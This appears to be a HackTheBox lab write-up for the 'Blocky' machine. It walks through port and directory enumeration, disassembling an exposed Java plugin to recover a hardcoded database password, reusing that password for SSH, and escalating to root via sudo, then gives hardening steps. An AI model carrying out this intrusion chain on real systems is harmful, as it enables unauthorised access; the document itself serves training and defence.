---
layout: post
title: HTB Blocky WriteUp
date: 2026-12-27
categories:
  - HackTheBox
  - HackTheBox-Linux
tags:
  - Linux
  - Apache
  - WordPress
  - Web-Fuzzing
  - Directory-Listing
  - Java
  - Bytecode-Disassembly
  - Hardcoded-Credentials
  - phpMyAdmin
  - Password-Reuse
  - SSH
  - Sudo-Abuse
  - LXD-Privilege-Escalation
  - Privilege-Escalation
  - Blue-Team
media_subpath: /assets/img/Blocky
---
![Desktop View](Blocky.png){: w="400"  h="400" }

# Blocky Skills

**Blocky CTF** is an Easy Linux machine where we will use the following skills:

- **Web Directory Fuzzing & Directory Listing Enumeration (`ffuf`)**
- **Java Archive Extraction & Bytecode Disassembly (`jar`, `javap`)**
- **Identifying Hardcoded Database Credentials in Compiled Code**
- **Database Access via `phpMyAdmin` & Credential Reuse over SSH**
- **Privilege Escalation via `sudo` Group Membership & Alternative `lxd` Container Escape**
- **Secrets Management & Apache Hardening (`Options -Indexes`) (Blue Team)**
- **Password Hygiene & Privileged Group Auditing (`sudo`, `lxd`) (Blue Team)**

---
## IP Address Enumeration

Using the usual `nmap` scan I've discovered ports **21, 22, 80 & 25565**:

```perl
❯ nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.7.202 -oG allPorts
Nmap scan report for 10.129.7.202
Host is up, received user-set (0.0055s latency).
Scanned at 2026-12-27 03:39:51 CET for 26s
Not shown: 65530 filtered tcp ports (no-response), 1 closed tcp port (reset)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE   REASON
21/tcp    open  ftp       syn-ack ttl 63
22/tcp    open  ssh       syn-ack ttl 63
80/tcp    open  http      syn-ack ttl 63
25565/tcp open  minecraft syn-ack ttl 63
```

Then I launched a basic group of scripts to seek more info from the open ports:

```java
❯ nmap -sCV -p21,22,80,25565 10.129.7.202 -oN targeted
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-27 03:40 +0100
Nmap scan report for blocky.htb (10.129.7.202)
Host is up (0.0068s latency).

PORT      STATE SERVICE   VERSION
21/tcp    open  ftp?
22/tcp    open  ssh       OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d6:2b:99:b4:d5:e7:53:ce:2b:fc:b5:d7:9d:79:fb:a2 (RSA)
|   256 5d:7f:38:95:70:c9:be:ac:67:a0:1e:86:e7:97:84:03 (ECDSA)
|_  256 09:d5:c2:04:95:1a:90:ef:87:56:25:97:df:83:70:67 (ED25519)
80/tcp    open  http      Apache httpd 2.4.18
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-generator: WordPress 4.8
25565/tcp open  minecraft Minecraft 1.11.2 (Protocol: 127, Message: A Minecraft Server, Users: 0/20)
Service Info: Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

So we have to check the following ports & services:

- **Port 21 -->  FTP**
- **Port 22 -->  OpenSSH 7.2p2 Ubuntu 4ubuntu2.2**
- **Port 80 -->  Apache httpd 2.4.18**
- **Port 25565 -->  Minecraft 1.11.2**

Let's see what we can find in port 80

---
## Port 80 Enumeration & Exploitation

At first I ran `whatweb`, to seek for some versions and technologies used in the website:

```bash
❯ whatweb http://blocky.htb
http://blocky.htb [200 OK] Apache[2.4.18], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.18 (Ubuntu)], IP[10.129.7.202], JQuery[1.12.4], MetaGenerator[WordPress 4.8], PoweredBy[WordPress,WordPress,], Script[text/javascript], Title[BlockyCraft &#8211; Under Construction!], UncommonHeaders[link], WordPress[4.8]
```

**WordPress** found, pretty old version also (4.8), let's take a look.

![Desktop View](BlockyMainPage.png)

After checking the website a bit, the only valuable resource found is the user `notch`.

Let's use `ffuf` to find directories.

```bash
❯ ffuf -c -fs 52227 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://blocky.htb/FUZZ -t 100

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://blocky.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 100
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 52227
________________________________________________

wiki                    [Status: 301, Size: 307, Words: 20, Lines: 10, Duration: 5ms]
wp-content              [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 5ms]
plugins                 [Status: 301, Size: 310, Words: 20, Lines: 10, Duration: 5ms]
wp-includes             [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 4ms]
javascript              [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 6ms]
wp-admin                [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 6ms]
phpmyadmin              [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 8ms]
server-status           [Status: 403, Size: 298, Words: 22, Lines: 12, Duration: 4ms]
:: Progress: [220559/220559] :: Job [1/1] :: 15625 req/sec :: Duration: [0:00:16] :: Errors: 0 ::
```

A few folders found, almost all of them are standard **WordPress** folders, but `/plugins` caught my eye.

The **Wordpress** plugins directory usually is located in `/wp-content/plugins`, so let's check it out

![Desktop View](BlockyPlugins.png)

We can see two `.jar` files, let's download the files and check them

```bash
❯ ll
.rw-rw-r-- ne4rby ne4rby 883 B  Sun Dec 27 02:59:19 2026  BlockyCore.jar
.rw-rw-r-- ne4rby ne4rby 520 KB Sun Dec 27 02:59:22 2026  griefprevention-1.11.2-3.1.1.298.jar
```
Let's extract its content using `jar`

```bash
❯ jar xf BlockyCore.jar
❯ ll
drwxr-xr-x root   root    26 B  Sun Dec 27 04:05:19 2026  com
drwxr-xr-x root   root    22 B  Sun Dec 27 04:05:19 2026  META-INF
```
Inside the folder `com/myfirstplugin` we can find a file named `BlockyCore.class`

```bash
❯ cd com/myfirstplugin
❯ ll
.rw-r--r-- root root 939 B Sun Jul  2 11:11:50 2017  BlockyCore.class
```

We can use `javap` to see the structure of the file

```bash
❯ javap -c BlockyCore
Warning: File ./BlockyCore.class does not contain class BlockyCore
Compiled from "BlockyCore.java"
public class com.myfirstplugin.BlockyCore {
  public java.lang.String sqlHost;

  public java.lang.String sqlUser;

  public java.lang.String sqlPass;

  public com.myfirstplugin.BlockyCore();
    Code:
         0: aload_0
         1: invokespecial #12                 // Method java/lang/Object."<init>":()V
         4: aload_0
         5: ldc           #14                 // String localhost
         7: putfield      #16                 // Field sqlHost:Ljava/lang/String;
        10: aload_0
        11: ldc           #18                 // String root
        13: putfield      #20                 // Field sqlUser:Ljava/lang/String;
        16: aload_0
        17: ldc           #22                 // String 8YsqfCTnvxAUeduzjNSXe22
        19: putfield      #24                 // Field sqlPass:Ljava/lang/String;
        22: return

  public void onServerStart();
    Code:
         0: return

  public void onServerStop();
    Code:
         0: return

  public void onPlayerJoin();
    Code:
         0: aload_0
         1: ldc           #33                 // String TODO get username
         3: ldc           #35                 // String Welcome to the BlockyCraft!!!!!!!
         5: invokevirtual #37                 // Method sendMessage:(Ljava/lang/String;Ljava/lang/String;)V
         8: return

  public void sendMessage(java.lang.String, java.lang.String);
    Code:
         0: return
}
```

We have found what look like credentials to the **SQL database**:

- **User -> root**
- **Pass -> 8YsqfCTnvxAUeduzjNSXe22**

In the `ffuf` output we also found a `/phpmyadmin` directory, let's try to use these credentials there

![Desktop View](BlockySQLLogin.png)

Bingo, we have access to the full **SQL Database**

After looking a bit around, I found the **user and hash** for the user `notch` under ***wordpress -> wp_users***

![Desktop View](BlockyNotchCreds.png)

- **User -> notch**
- **Hash -> $P$BiVoTj899ItS1EZnMhqeqVbrZI4Oq0/**

I tried cracking this **hash**, but I didn't get results

After some more testing, I realized that the `phpmyadmin` password also works for the user `notch` via `SSH`

```bash
❯ ssh notch@10.129.7.202
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
notch@10.129.7.202's password: 
Welcome to Ubuntu 16.04.2 LTS (GNU/Linux 4.4.0-62-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

7 packages can be updated.
7 updates are security updates.


Last login: Sat Dec 26 21:31:14 2026 from 10.10.16.81
notch@Blocky:~$  
```

## Shell as `notch`

The **privilege escalation** in this machine is as plain as it gets, the user `notch` is inside the `sudo` group

```bash
notch@Blocky:~$ id
uid=1000(notch) gid=1000(notch) groups=1000(notch),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),110(lxd),115(lpadmin),116(sambashare)
```

We just need to execute a `bash` as `root`

```bash
notch@Blocky:~$ sudo bash
[sudo] password for notch: 
root@Blocky:~# id
uid=0(root) gid=0(root) groups=0(root)
```

We can now read the **flags**:

```bash
root@Blocky:~# cat /home/notch/user.txt /root/root.txt 
16497d20*******************6b8e3
c9872797*******************27730
```

The user `notch` is also in the group `lxd`, that is also exploitable to gain privileges.

You can check the step-by-step exploitation of the `lxd` group in my [HTB Shocker WriteUp](https://ne4rby.github.io/posts/shockerwriteup/#abusing-lxd-group-to-escalate-privileges).

---

## Remedying and Securing the Machine

Since we accessed **Blocky** directly via `SSH` and escalated privileges using `sudo bash` without dropping any payloads or backdoor users on disk we don't need an artifact cleanup phase here. We can jump straight into fixing every misconfiguration that made this compromise possible.

### 1. Disabling Directory Listing & Removing Exposed `.jar` Files

Our entire attack chain started because Apache allowed directory listing on `/plugins`, letting us browse and download `BlockyCore.jar` directly from the web root.

**Why was it vulnerable?**

When Apache's `Indexes` option is enabled on a directory without an `index.html` or `index.php`, the server automatically renders a clickable listing of every file inside. Storing application artifacts (like Minecraft plugin `.jar` files) inside `/var/www/html` turns a convenience folder into a public leak.

**How to fix it:**

1. Remove the `.jar` files from the web root (move them to the Minecraft server directory outside `/var/www/html`):

```bash
root@Blocky:~# rm -f /var/www/html/plugins/*.jar
```

2. Disable directory listing globally by editing `/etc/apache2/apache2.conf` (removing `Indexes` from the `<Directory /var/www/>` block) and reload Apache:

```bash
root@Blocky:~# sed -i 's/Options Indexes FollowSymLinks/Options -Indexes +FollowSymLinks/g' /etc/apache2/apache2.conf
root@Blocky:~# service apache2 reload
```

---

### 2. Removing Hardcoded Credentials & Securing MySQL

Running `javap -c` on `BlockyCore.class` revealed hardcoded credentials (`root` / `8YsqfCTnvxAUeduzjNSXe22`) for the local MySQL instance.

**Why was it vulnerable?**

Compiling Java source code into `.class` or `.jar` files does not protect embedded secrets—JVM bytecode can be disassembled or decompiled in seconds. Worse, the plugin connected as the database `root` account instead of a restricted service user.

**How to fix it:**

1. **Remove secrets from source code:** Refactor the plugin to load database credentials from environment variables or an external configuration file outside the web root with strict permissions (`chmod 600`).
2. **Use a dedicated low-privilege DB user:** Never configure applications or game plugins to connect as MySQL `root`. Create a dedicated user restricted strictly to the tables it needs.
3. **Rotate the compromised password immediately** (and update `wp-config.php` afterward so WordPress does not break):

```bash
root@Blocky:~# mysql -u root -p -e "ALTER USER 'root'@'localhost' IDENTIFIED BY '<NEW_STRONG_PASSWORD>'; FLUSH PRIVILEGES;"
```

*(Note: verify your exact MySQL version syntax if running an older 5.x release.)*

---

### 3. Eliminating Password Reuse & Restricting `phpMyAdmin`

We turned database access into a full system foothold because the leaked MySQL `root` password was reused for `notch`'s SSH login, and `/phpmyadmin` was exposed to the entire network.

**How to fix it:**

1. Rotate `notch`'s system password immediately so it is unique and unrelated to the database credentials:

```bash
root@Blocky:~# passwd notch
```

2. Harden `SSH` in `/etc/ssh/sshd_config` to disable password authentication and root logins in favor of SSH keys, then restart the service:

```bash
root@Blocky:~# sed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config
root@Blocky:~# sed -i 's/^#*PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config
root@Blocky:~# service ssh restart
```

3. Restrict `/phpmyadmin` to `localhost` (forcing administrators to reach it over an SSH tunnel instead of exposing it publicly). Inside `/etc/apache2/conf-available/phpmyadmin.conf`, add `Require local` inside the `<Directory /usr/share/phpmyadmin>` block, then reload Apache:

```bash
root@Blocky:~# service apache2 reload
```

---

### 4. Auditing Privileged Groups (`sudo`, `lxd`) & Firewall Filtering

Once authenticated as `notch`, membership in the `sudo` group (gid `27`) granted unrestricted `root` access, and membership in `lxd` (gid `110`) offered an equivalent container-escape path.

**How to fix it:**

1. Apply the principle of least privilege by removing `notch` from `lxd`, `adm`, and (if full administrative access is not required) `sudo`, replacing broad group access with tightly scoped `visudo` rules:

```bash
root@Blocky:~# gpasswd -d notch lxd
root@Blocky:~# gpasswd -d notch adm
root@Blocky:~# gpasswd -d notch sudo
```

2. Restrict exposed ports using `ufw`, allowing only the services that actually need external reachability (for example, closing FTP if unused and allowing `25565/tcp` only if the Minecraft server must be public):

```bash
root@Blocky:~# ufw default deny incoming
root@Blocky:~# ufw allow 22/tcp
root@Blocky:~# ufw allow 80/tcp
root@Blocky:~# ufw enable
```

> **Blocky** runs **Ubuntu 16.04.2 LTS** (kernel `4.4.0-62`), **WordPress 4.8**, **OpenSSH 7.2p2**, and **Apache 2.4.18**—all long past End-of-Life. In a real production setup, treat these steps as immediate containment while planning a full upgrade to a supported OS and CMS stack.
{: .prompt-warning }

---

## Final Thoughts

**Blocky** is a great example of how a chain of everyday operational mistakes can lead to full system compromise without exploiting a single memory corruption bug or public CVE. The key on the enumeration side was checking `/plugins`, inspecting the exposed `.jar` artifact instead of skipping over it, and remembering that compiled Java bytecode is not a safe place to hide credentials.

Once we pulled the MySQL `root` password out of `BlockyCore.class`, human error closed the loop: password reuse turned a database leak into an immediate SSH shell as `notch`, and unrestricted membership in both `sudo` and `lxd` made privilege escalation trivial.

From a Blue Team perspective, **Blocky** drives home the fundamentals—disable directory listing (`Options -Indexes`), keep build artifacts out of the web root, never hardcode or reuse passwords across services, restrict admin panels like `phpMyAdmin` to internal access, and regularly audit privileged local groups.

---

![Desktop View](BlockyPwn.png)

---
**Thanks for reading! I'd appreciate it if you took a look at my other posts :)**


